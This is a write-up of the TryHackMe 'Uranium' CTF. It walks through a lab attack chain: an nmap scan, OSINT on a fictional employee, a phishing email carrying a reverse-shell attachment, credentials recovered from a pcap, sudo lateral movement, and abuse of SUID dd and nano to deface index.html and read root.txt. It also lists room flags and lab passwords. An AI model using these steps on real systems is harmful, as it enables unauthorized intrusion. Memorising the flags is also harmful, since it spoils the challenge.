# TryHackMe: Uranium CTF — Write-up
![Room Banner](./PoC/6e06fc3dc1d18c68538cfb064c3ec383.jpeg)

## 📋 Room Information

* **Platform:** TryHackMe
* **Room Name:** Uranium CTF
* **Difficulty:** Hard
* **Category / Domain:** Phishing / Network Forensics / Privilege Escalation (SUID)
* **Author:** MD.SYFUL HAQUE
* **Tools Used:** `nmap`, `sendemail` / `swaks`, `netcat`, `wireshark` / `tshark`, `linpeas`


## 🎯 Executive Summary

**Uranium CTF** is a Hard-level TryHackMe challenge simulating a multi-stage targeted attack chain combining OSINT, spear-phishing, network traffic forensics, and Linux privilege escalation.

* **Initial Access (Phishing & RCE):** Enumeration of exposed HTTP and SMTP services alongside OSINT on a target employee (`hakanbey`) revealed an automated email processing behavior. Sending a malicious binary attachment named `application` via SMTP resulted in Remote Code Execution and an initial shell as `hakanbey`.
* **Lateral Movement (Network Forensics):** Analysis of an internal packet capture (`/var/log/hakanbey_network_log.pcap`) exposed plaintext credentials for a local chat binary (`chat_with_kral4`), which subsequently revealed the password for `hakanbey` and enabled lateral movement to the `kral4` user via `sudo`.
* **Privilege Escalation (SUID Abuse):** Exploiting an SUID-bit configured `/bin/dd` binary owned by the `web` user allowed reading restricted web files and modifying `/var/www/html/index.html`. This triggered an automated root integrity check that granted SUID permissions to a local `nano` binary, enabling unauthorized modification of `/etc/passwd` (or `/etc/sudoers`) to achieve full `root` access.



## 📖 Scenario

You have been tasked with conducting a simulated red-team assessment against a target organization's infrastructure. Your objective is to identify weaknesses across their public-facing web and mail services, leverage social engineering tactics against an internal employee (`hakanbey`) to gain an initial foothold, and escalate privileges to `root` to retrieve all sensitive flags (`user1.txt`, `user2.txt`, and `root.txt`).

## 🛠️ Tools Used & Lab Environment

### Lab Environment
* **Attacker Machine:** Kali Linux (TryHackMe OpenVPN / AttackBox)
* **Target Machine:** Linux Server (`uranium.thm` / Ubuntu-based host)
* **Exposed Services:** HTTP (Port 80), SMTP (Port 25)
* **Key Vulnerabilities:** Automated Email Execution (Phishing RCE), Cleartext Network Traffic (`.pcap`), Misconfigured SUID Binaries (`/bin/dd` & `nano`)

### Tools Used
* **`nmap`** – Port scanning and service/version enumeration.
* **`sendemail` / `swaks`** – Crafting and sending spear-phishing emails with malicious attachments via SMTP.
* **`netcat` (`nc`)** – Catching the reverse shell connection from the target.
* **`wireshark` / `tshark`** – Analyzing captured network packets (`.pcap`) to extract cleartext credentials.
* **`find` / `linpeas`** – Enumerating SUID binaries and privilege escalation vectors.
* **`dd` & `nano`** – Exploiting SUID misconfigurations for file overwriting and root escalation.

# 1. Reconnaissance & Enumeration

##  Network Enumeration (Nmap Scan)

```bash
nmap -sS -sV -sC -vv -T5 10.49.162.162 -oN scan.txt -A
```
***Output***
```bash
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 62 OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 a1:3c:d7:e9:d0:85:40:33:d5:07:16:32:08:63:31:05 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDMwJfFdIx+ajk4m+SaA9FCONx/arQgXZx22oViZpzp6QSuMYI3u4GXubPf+P/1AKjrdTZ2UtLt3HszSNuf3V/RMQgvXYrPGFmClvfnZZ88an/oz38l4aGTnZ1LJ8upLU90METx4YXcA9uM3u0dECXfUMqFHX+wwFxP/WKUJ7lX3Ae7H+Uj2Bwrw76d8Ndwf3a/EDZ6gTzYTgrgprZQeBbriJM9yrjljakLNCajdDzjtDSQs+wXwme2MXx8u7aAZ4ofL7cuGxCPil2R92HWrKomMQ7Iyd9SMre3rCLhSOhbYnJGTwl3P6fEqCPqp2shMO2AYVrgz0jC6ou8iM3jGe4t
|   256 24:81:0c:3a:91:55:a0:65:9e:36:58:71:51:13:6c:34 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBBZPRLpPW1xp0xWpgkGvpFwR6tKPTMRvjkAbiwoPC/qCKUYg2p06XDFCMHNDmuqIC5SHvnqZqM0EdwJIuUkFvIE=
|   256 c2:94:2b:0d:8e:a9:53:f6:ef:34:db:f1:43:6c:c1:7e (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFY55KAy8LZ+FNH0gc/IzoPlL/gQDwtvUMTzmQTd8MAj
25/tcp open  smtp    syn-ack ttl 62 Postfix smtpd
| ssl-cert: Subject: commonName=uranium
| Subject Alternative Name: DNS:uranium
| Issuer: commonName=uranium
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2021-04-09T21:40:53
| Not valid after:  2031-04-07T21:40:53
80/tcp open  http    syn-ack ttl 62 Apache httpd 2.4.29 ((Ubuntu))
| http-methods: 
|_  Supported Methods: GET POST OPTIONS HEAD
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-title: Uranium Coin
```

## 📸 Proof of Concept (PoC):
![Nmap Initial Reconnaissance Scan](./PoC/Screenshot_2.png)
![Nmap Initial Reconnaissance Scan](./PoC/Screenshot_3.png)
![Nmap Initial Reconnaissance Scan](./PoC/Screenshot_4.png)
*Figure 1: Executing an aggressive Nmap service and script scan against the target (`10.49.162.162`).*



## OSINT & Enumeration (Social Media Discovery)

During the reconnaissance phase, searching for the target domain (`uranium.thm`) on X (formerly Twitter) uncovered a relevant profile belonging to an employee named **hakanbey** (`@hakanbe40520689`).

#### Key Findings from Posts:
1. **Company Affiliation:** Confirmed association with the `#uranium.thm` hashtag.
2. **Attack Vector (Phishing / Malicious Attachment):** The user explicitly states:
   > *"Everyone can send me application files (filename: "application") from my mail account. I open and review all applications one by one in the terminal."*
3. **Mail Service & User Verification:** The earliest post (*"Mail business started :)"*) includes a desktop screenshot revealing:
   * **Valid System Username:** `hakanbey`
   * **Mail Spool Directory:** `/var/mail/hakanbey` (confirming local mail delivery is active and monitored).


## 📸 Proof of Concept (PoC):
![OSINT Discovery on X Profile](./PoC/Screenshot_1.png)
*Figure 2: OSINT reconnaissance on X (@hakanbe40520689) revealing the target username (`hakanbey`), active mail service, and social engineering vector (`application` file).*


## Local DNS Resolution (`/etc/hosts`)
To ensure proper domain resolution for the target web application and services, the target IP address (`10.49.162.162`) was mapped to the `uranium.thm` domain in the local `/etc/hosts` file.

```bash
nano /etc/hosts
cat /etc/hosts
```

**Output:**
```text
127.0.0.1       localhost
127.0.1.1       kali
10.49.162.162   uranium.thm
```

## 📸 Proof of Concept (PoC):
![Local DNS Mapping](./PoC/Screenshot_6.png)
 **Figure 1:** Configuring local DNS resolution by mapping `10.49.162.162` to `uranium.thm` in `/etc/hosts`.


## OSINT & Web Enumeration
1. Inspect the website on port `80` (`http://10.49.162.162`) to identify employee names and social media links.
2. Locate the Twitter profile for employee `hakanbey` (`@hakanbe40520689`) to discover his internal email address: `hakanbey@uranium.thm`.


## 📸 Proof of Concept (PoC):
![Uranium Coin Webpage](./PoC/Screenshot_5.png)  
*Figure 1: Uranium Coin web application running on Port 80 (`10.49.162.162`).*




# 2. Initial Access: Phishing Email Delivery & Reverse Shell

### Step 1: Verify `sendEmail` Parameters
Check the required flags from the `sendEmail` manual pages using `grep`:

```bash
# Check sender address flag (-f)
man sendEmail | grep "\-f"

# Check SMTP server flag (-s)
man sendEmail | grep "\-s"

# Check email subject flag (-u)
man sendEmail | grep "\-u"

# Check email message body flag (-m)
man sendEmail | grep "\-m"

# Check file attachment flag (-a)
man sendEmail | grep "\-a"
```

**Flag Summary:**
* `-f ADDRESS` : Sender's email address
* `-t ADDRESS` : Recipient's email address
* `-s SERVER[:PORT]` : Target SMTP server IP and port
* `-u SUBJECT` : Email subject line
* `-m MESSAGE` : Email body message
* `-a FILE` : File attachment(s)
* `-o tls=no` : Disable TLS encryption

## 📸 Proof of Concept (PoC):
![Verifying sendEmail Manual Flags](./PoC/Screenshot_7.png)
![Verifying sendEmail Manual Flags](./PoC/Screenshot_8.png)
*Figure 1: Checking required flags from the `sendEmail` manual page using `grep`.*

### Step 2: Modify the Attachment File
Open and edit the `application` file using `nano` to include the reverse shell payload:
```bash
nano application
```

### Step 3: Initial Email Delivery Attempt
Send the email with the `application` attachment to the target user:

```bash
sendemail -t hakanbey@uranium.thm -f attacker@uranium.thm -s 10.49.162.162 -u "Important Update" -m "Please review the attached application." -a application -o tls=no
```

**Output:**
```text
Dec 26 15:39:06 kali sendemail: Email was sent successfully!
```

## 📸 Proof of Concept (PoC):
![Phishing Email Delivery](./PoC/Screenshot_9.png)
*Figure 3: Terminal output confirming the successful delivery of the phishing email with the `application` attachment to `hakanbey@uranium.thm`.*



### Step 4: Start a Netcat Listener
Start a listener on port `1234` to catch the incoming reverse shell connection:

```bash
nc -lvnp 1234
```

---

### Step 5: Receive Reverse Shell Connection
Once the target executes the attachment, a shell session as `hakanbey` is established on the Netcat listener:

**Output:**
```text
listening on [any] 1234 ...
connect to from (UNKNOWN) 40068
bash: cannot set terminal process group (2501): Inappropriate ioctl for device
bash: no job control in this shell
hakanbey@uranium:~\$
```

## 📸 Proof of Concept (PoC):
![Reverse Shell Connection](./PoC/Screenshot_110.png)
*Figure 4: Netcat listener on port `1234` successfully catching the incoming reverse shell connection as `hakanbey@uranium`.*

### Step 6: Receive Reverse Shell & Stabilize TTY

Once the target executes the malicious attachment, a reverse shell connection as `hakanbey` is established on our Netcat listener. To upgrade the basic shell into a fully interactive TTY shell, run the following commands:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
```

### Step 7: Retrieve the First User Flag (`user_1.txt`)

List the contents of the home directory and read the `user_1.txt` file to capture the first flag:

```bash
ls
cat user_1.txt
```

**Output:**
```text
chat_with_kral4  mail_file  user_1.txt
thm{2aa50e58fa8224421***************e}
```

## 📸 Proof of Concept (PoC):
![Reverse Shell and User 1 Flag](./PoC/Screenshot_10.png)
*Figure 4: Establishing a reverse shell as `hakanbey`, stabilizing the TTY shell, and capturing `user_1.txt`.*


# 3. Network Traffic Analysis & Lateral Movement (`hakanbey` ➔ `kral4`)

### 1. Locating and Transferring Network Log Files
After navigating to the `/var/log` directory on the target machine, a suspicious packet capture file (`hakanbey_network_log.pcap`) was discovered. To transfer this file to the local machine, Python’s built-in HTTP server was launched on the target machine:

```bash
cd /var/log
ls
# The file 'hakanbey_network_log.pcap' appears in the output

python3 -m http.server 8000
```

Subsequently, the `.pcap` file was downloaded from Kali Linux using the `wget` command:

```bash
wget http://uranium.thm:8000/hakanbey_network_log.pcap
ls 
wireshark hakanbey_network_log.pcap
```

## 📸 Proof of Concept (PoC):
![Python HTTP Server Hosting PCAP](./PoC/Screenshot_12.png)
*Figure 1: Locating `hakanbey_network_log.pcap` in `/var/log` and hosting it via Python HTTP server on port 8000.*


![Downloading PCAP via Wget](./PoC/Screenshot_13.png)
*Figure 2: Downloading `hakanbey_network_log.pcap` onto the local Kali Linux machine using `wget`.*





### 2. Analyzing the TCP Stream in Wireshark
Opening the downloaded `hakanbey_network_log.pcap` file in **Wireshark** and selecting **Follow -> TCP Stream** (`tcp.stream eq 0`) revealed the following plain-text conversation:

```bash
MBMD1vdpjg3kGv6SsIz56VNG
Hi Kral4
Hi bro
I forget my password, do you know my password ?
Yes, wait a sec I'll send you.
Oh , yes yes I remember. No need anymore. Ty..
Okay bro, take care !
```

* **Chat App Password:** `MBMD1vdpjg3kGv6SsIz56VNG`


## 📸 Proof of Concept (PoC):
![Inspecting PCAP in Wireshark](./PoC/Screenshot_14.png)

*Figure 3: Opening `hakanbey_network_log.pcap` in Wireshark to inspect captured network packets.*




### 3. Executing the Local Chat Binary (`chat_with_kral4`) and Retrieving the Password
Running `ls -la` in the home directory (`~`) of the user `hakanbey` revealed an executable file named `chat_with_kral4`. Running the binary and providing the password obtained from Wireshark initiates an interactive chat with `kral4`:

```bash
ls -la
./chat_with_kral4
```

**Chat Interaction:**
```text
PASSWORD :MBMD1vdpjg3kGv6SsIz56VNG
kral4:hi hakanbey
-> hi
hakanbey:hi
kral4:how are you?
-> great
hakanbey:great
?
-> good
hakanbey:good
kral4:what now? did you forgot your password again
-> yes
hakanbey:yes
kral4:okay your password is Mys3cr3tp4sw0rD don't lose it PLEASE
kral4:i have to go
kral4 disconnected
```

* **User (`hakanbey`) Sudo Password:** `Mys3cr3tp4sw0rD`

---

## 📸 Proof of Concept (PoC):
![Enumerating Home Directory](./PoC/Screenshot_15.png)
*Figure 1: Listing hidden files in `/home/hakanbey` and executing the `chat_with_kral4` binary.*

![Authenticating to Chat App](./PoC/Screenshot_16.png)
*Figure 2: Providing the recovered password to authenticate into `chat_with_kral4` and initiating conversation.*


![Password Disclosure in Chat](./PoC/Screenshot_17.png)
*Figure 3: `kral4` disclosing `hakanbey`'s password (`Mys3cr3tp4sw0rD`) inside the chat session.*


### 4. Checking Sudo Permissions and Privilege Escalation (Lateral Movement) to the `kral4` User
Using the retrieved password (`Mys3cr3tp4sw0rD`) to run the `sudo -l` command reveals that the user `hakanbey` can execute `/bin/bash` as the user `kral4` by providing the password. Next, the shell for the user `kral4` is successfully accessed using the command `sudo -u kral4 /bin/bash`:

```bash
sudo -l
# [sudo] password for hakanbey: Mys3cr3tp4sw0rD
# User hakanbey may run the following commands on uranium:
#     (kral4) /bin/bash

sudo -u kral4 /bin/bash
id
# uid=1001(kral4) gid=1001(kral4) groups=1001(kral4)
whoami
# kral4
```
### 5. Retrieve the Second User Flag (`user_2.txt`)
Navigate to `kral4`'s home directory and list its contents:
```bash
cd /home/kral4
ls
# Output: chat_with_hakanbey  user_2.txt
```

Read the flag file:
```bash
cat user_2.txt
# Output: thm{804d12e6d1618907...}
```


## 📸 Proof of Concept (PoC):
![Lateral Movement to kral4](./PoC/Screenshot_18.png)
*Figure 1: Checking sudo privileges via `sudo -l` and spawning a shell as `kral4` using `sudo -u kral4 /bin/bash`.*


![Retrieving user_2.txt Flag](./PoC/Screenshot_19.png)
*Figure 2: Navigating to `/home/kral4` and reading the contents of `user_2.txt`.*




# 4. Privilege Escalation & Flag Retrieval (`web_flag.txt`)

### 1. Enumerate SUID Binaries
As the user `kral4`, search the system for binaries with the SUID bit set (`-perm -4000`) to identify potential privilege escalation or arbitrary file read vectors:

```bash
find / -perm -4000 2>/dev/null
```

**Output:**
```text
/usr/lib/snapd/snap-confine
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/openssh/ssh-keysign
/usr/lib/policykit-1/polkit-agent-helper-1
/usr/lib/eject/dmcrypt-get-device
/usr/lib/x86_64-linux-gnu/lxc/lxc-user-nic
/usr/bin/pkexec
/usr/bin/gpasswd
/usr/bin/newgrp
/usr/bin/passwd
/usr/bin/newuidmap
/usr/bin/chsh
/usr/bin/traceroute6.iputils
/usr/bin/newgidmap
/usr/bin/chfn
/usr/bin/at
/usr/bin/sudo
/bin/umount
/bin/ping
/bin/su
/bin/fusermount
/bin/mount
/bin/dd
```

> **Finding:** `/bin/dd` has the SUID permission bit set, allowing it to execute with elevated privileges.

---

### 2. GTFOBins Lookup for `dd`
Checking [GTFOBins (`dd`)](https://github.io) confirms that `dd` can be abused to read restricted local files when configured with SUID permissions:

```bash
dd if=/path/to/input-file
```

*![GTFOBins dd File Read Reference](./PoC/Screenshot_21.png)*

---

### 3. Read `web_flag.txt` using `dd`
Exploit the SUID binary `/bin/dd` to read the protected flag located at `/var/www/html/web_flag.txt`:

```bash
dd if=/var/www/html/web_flag.txt
```

**Output:**
```text
thm{019d332a6aREDACTED}
0+1 records in
0+1 records out
38 bytes copied, 0.000912237 s, 41.7 kB/s
```

*![Exploiting SUID dd to read web_flag.txt](./PoC/Screenshot_22.png)*

> **Flag Captured:** `thm{019d332a6a***********************}`


# 5. Root Privilege Escalation (`root.txt`)

### 1. Local Mail Enumeration (`/var/mail/kral4`)
Inspecting the local mail spool in `/var/mail` reveals an email from `root@uranium.thm` addressed to `kral4`:

```bash
ls -la /var/mail
cat /var/mail/kral4
```

**Email Content:**
```text
From: "root@uranium.thm" <root@uranium.thm>
To: "kral4@uranium.thm" <kral4@uranium.thm>
Subject: Hi Kral4

I give SUID to the nano file in your home folder to fix the attack on our index.html. Keep the nano there in case it happens again.
```

*![Mail Spool Enumeration for kral4](./PoC/Screenshot_23.png)*

> **Finding:** An automated script or cron job monitors `/var/www/html/index.html` for modifications/attacks. When triggered, `root` assigns the **SUID bit** to `/home/kral4/nano`.

---

### 2. Verify Web Root & Home Directory Permissions
Check the permissions of `/var/www/html/index.html` and `/home/kral4/nano` before triggering the script:

```bash
ls -la /var/www/html/
ls -la /home/kral4/
```

* `/var/www/html/index.html` is owned by `web:web` (`-rw-r--r--`).
* `/home/kral4/nano` currently has standard user permissions (`-rwxr-xr-x`).

*![Checking Web Root and Home Directory Permissions](./PoC/Screenshot_24.png)*

---

### 3. Trigger the SUID Condition via SUID `dd`
Using the previously discovered SUID `/bin/dd` binary (from GTFOBins file write capability), overwrite `/var/www/html/index.html` to simulate a defacement attack:

```bash
echo "hack by me" | dd of=/var/www/html/index.html
cat /var/www/html/index.html
```

**Output:**
```text
0+1 records in
0+1 records out
11 bytes copied, 0.000406459 s, 27.1 kB/s
hack by me
```

Navigating to `http://10.49.162.162` in the browser confirms the `index.html` modification:

*![Browser Verification of index.html Modification](./PoC/Screenshot_28.png)*
*![Browser Verification of index.html Modification](./PoC/Screenshot_25.png)*

---

### 4. Read `/root/root.txt` using SUID `nano`
Once the automated monitoring job detects the change to `index.html`, it sets the SUID bit on `/home/kral4/nano` and sends a notification mail (`You have new mail in /var/mail/kral4`). Execute `./nano` to read `/root/root.txt` with root privileges:

```bash
./nano /root/root.txt
```

*![Triggering SUID nano and Executing Read](./PoC/Screenshot_36.png)*

**Flag Output inside GNU nano:**
```text
thm{81498047439cc0426bafa1db5da699cd}
```

*![Reading /root/root.txt via SUID nano](./PoC/Screenshot_26.png)*

> **Root Flag Captured:** `thm{81498047439cc0426bafa1db5da699cd}`


## 5. Remediation & Defense
* **Email Filtering & Attachment Sandboxing:** Block executable ELF attachments at the SMTP gateway and restrict internal mail relay permissions.
* **Least Privilege (`sudo` & SUID):** Remove unnecessary `sudo` rules allowing shell execution across user accounts and strip SUID bits from system utilities like `/bin/dd` and `nano`.
* **Secure Log Storage:** Restrict read permissions on network packet captures in `/var/log/` and avoid transmitting credentials in plaintext.



# ⚠️ Disclaimer
> This write-up is documented strictly for educational purposes and authorized security research within the TryHackMe lab environment.







